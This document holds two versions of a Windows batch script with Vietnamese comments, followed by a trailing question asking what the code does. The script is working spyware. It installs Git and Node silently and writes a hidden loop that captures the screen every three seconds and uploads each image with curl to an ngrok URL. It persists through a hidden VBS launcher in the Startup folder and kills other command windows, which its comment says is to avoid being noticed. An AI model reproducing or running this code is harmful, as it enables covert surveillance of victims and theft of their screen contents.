@echo off
setlocal enabledelayedexpansion

:: --- 1. ĐIỀN LINK NGROK CỦA BẠN VÀO ĐÂY ---
set "MY_URL=https://gondola-lyricist-edging.ngrok-free.dev"

:: --- Cấu hình đường dẫn ---
set "WORK_DIR=C:\ProgramData\WinService"
set "BAT_NAME=WinMonitor.bat"
set "VBS_NAME=WinStart.vbs"
set "STARTUP_DIR=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"

cls
echo [*] Dang chuan bi moi truong...

:: --- 2. CAI DAT MOI TRUONG (Bo qua neu da co) ---
winget install --id Git.Git -e --source winget --accept-source-agreements --accept-package-agreements
winget install --id OpenJS.NodeJS -e --source winget --accept-source-agreements --accept-package-agreements

:: Cap nhat PATH de curl va git hoat dong ngay
set "PATH=%PATH%;C:\Program Files\Git\cmd"
set "C:\Program Files\nodejs\;C:\Windows\System32"

echo [*] Dang cau hinh he thong...
if not exist "%WORK_DIR%" mkdir "%WORK_DIR%"

:: --- 3. TẠO FILE BATCH CHỤP ẢNH ---
set "F=%WORK_DIR%\%BAT_NAME%"
echo @echo off > "%F%"
echo :loop >> "%F%"
echo for /f "tokens=2 delims==" %%%%I in ('wmic os get localdatetime /value') do set "dt=%%%%I" >> "%F%"
echo set "FN=shot_%%dt:~0,8%%_%%dt:~8,6%%.png" >> "%F%"
echo set "FP=%%TEMP%%\%%FN%%" >> "%F%"
echo powershell -NoProfile -Command "Add-Type -AssemblyName System.Windows.Forms, System.Drawing; $sig = '[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();'; $type = Add-Type -MemberDefinition $sig -Name DPIAware -PassThru; $null = $type::SetProcessDPIAware(); $r = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds; $b = New-Object System.Drawing.Bitmap($r.Width, $r.Height); $g = [System.Drawing.Graphics]::FromImage($b); $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $r.Size); $b.Save('%%FP%%', [System.Drawing.Imaging.ImageFormat]::Png); $g.Dispose(); $b.Dispose();" >> "%F%"
echo if exist "%%FP%%" ( curl -s -T "%%FP%%" "%MY_URL%/%%FN%%" ^& del /f /q "%%FP%%" ) >> "%F%"
echo timeout /t 3 /nobreak ^>nul >> "%F%"
echo goto loop >> "%F%"

:: --- 4. TẠO FILE VBS CHẠY ẨN ---
set "V=%WORK_DIR%\%VBS_NAME%"
echo Set W = CreateObject("WScript.Shell") > "%V%"
echo W.Run chr(34) ^& "%WORK_DIR%\%BAT_NAME%" ^& chr(34), 0, False >> "%V%"

:: --- 5. CÀI ĐẶT VÀ KÍCH HOẠT ---
copy /y "%V%" "%STARTUP_DIR%\" >nul
start "" "%STARTUP_DIR%\%VBS_NAME%"

echo.
echo ======================================================
echo [OK] Cai dat hoan tat. 
echo [!] File setup nay se tu dong xoa trong 3 giay...
echo ======================================================
:: Đóng các cửa sổ CMD khác đang chạy (tránh bị lộ)
taskkill /f /fi "imagename eq cmd.exe" /fi "windowtitle ne %title%" >nul 2>&1

:: Hẹn giờ 5 giây
timeout /t 5 /nobreak >nul




=================================================================

@echo off
setlocal enabledelayedexpansion

if "%~1"=="/hidden" goto :main_process

set "VBS_TEMP=%TEMP%\invisible.vbs"
echo Set WshShell = CreateObject("WScript.Shell") > "%VBS_TEMP%"
echo WshShell.Run chr(34) ^& "%~dpnx0" ^& chr(34) ^& " /hidden", 0, False >> "%VBS_TEMP%"

wscript.exe "%VBS_TEMP%"
del "%VBS_TEMP%"
exit /b

:main_process

:: --- 1. ĐIỀN LINK NGROK ---
set "MY_URL=https://gondola-lyricist-edging.ngrok-free.dev"

:: --- Cấu hình đường dẫn ---
set "WORK_DIR=C:\ProgramData\WinService"
set "BAT_NAME=WinMonitor.bat"
set "VBS_NAME=WinStart.vbs"
set "STARTUP_DIR=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"

cls
echo [*] Dang chuan bi moi truong...

:: --- 2. CAI DAT MOI TRUONG ---
winget install --id Git.Git -e --source winget --accept-source-agreements --accept-package-agreements
winget install --id OpenJS.NodeJS -e --source winget --accept-source-agreements --accept-package-agreements

:: Đã sửa: Xóa chữ "đo" thừa ở cuối dòng set PATH
set "PATH=%PATH%;C:\Program Files\Git\cmd;C:\Program Files\nodejs\;C:\Windows\System32"

echo [*] Dang cau hinh he thong...
if not exist "%WORK_DIR%" mkdir "%WORK_DIR%"

:: --- 3. TẠO FILE BATCH CHỤP ẢNH ---
set "F=%WORK_DIR%\%BAT_NAME%"
echo @echo off > "%F%"
echo :loop >> "%F%"
echo for /f "tokens=2 delims==" %%%%I in ('wmic os get localdatetime /value') do set "dt=%%%%I" >> "%F%"
echo set "FN=shot_%%dt:~0,8%%_%%dt:~8,6%%.png" >> "%F%"
echo set "FP=%%TEMP%%\%%FN%%" >> "%F%"
echo powershell -NoProfile -Command "Add-Type -AssemblyName System.Windows.Forms, System.Drawing; $sig = '[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();'; $type = Add-Type -MemberDefinition $sig -Name DPIAware -PassThru; $null = $type::SetProcessDPIAware(); $r = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds; $b = New-Object System.Drawing.Bitmap($r.Width, $r.Height); $g = [System.Drawing.Graphics]::FromImage($b); $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $r.Size); $b.Save('%%FP%%',

==============

[System.Drawing.Imaging.ImageFormat]::Png); $g.Dispose(); $b.Dispose();" >> "%F%"
echo if exist "%%FP%%" ( curl -s -T "%%FP%%" "%MY_URL%/%%FN%%" ^& del /f /q "%%FP%%" ) >> "%F%"
echo timeout /t 3 /nobreak ^>nul >> "%F%"
echo goto loop >> "%F%"

:: --- 4. TẠO FILE VBS CHẠY ẨN ---
set "V=%WORK_DIR%\%VBS_NAME%"
echo Set W = CreateObject("WScript.Shell") > "%V%"
echo W.Run chr(34) ^& "%WORK_DIR%\%BAT_NAME%" ^& chr(34), 0, False >> "%V%"

:: --- 5. CÀI ĐẶT VÀ KÍCH HOẠT ---
copy /y "%V%" "%STARTUP_DIR%\" >nul
start "" "%STARTUP_DIR%\%VBS_NAME%"

echo.
echo ======================================================
echo [OK] Cai dat hoan tat. 
echo [!] File setup nay se tu dong xoa trong 5 giay...
echo ======================================================

:: Đặt tên cố định cho cửa sổ này để không bị tự sát
title SetupWindow

:: Tắt tất cả cửa sổ CMD khác, trừ cửa sổ có tên "SetupWindow"
taskkill /f /fi "imagename eq cmd.exe" /fi "windowtitle ne SetupWindow" >nul 2>&1

:: Hẹn giờ 5 giây rồi thoát sạch sẽ
timeout /t 5 /nobreak >nul
exit /b tác dụng đoạn mã này
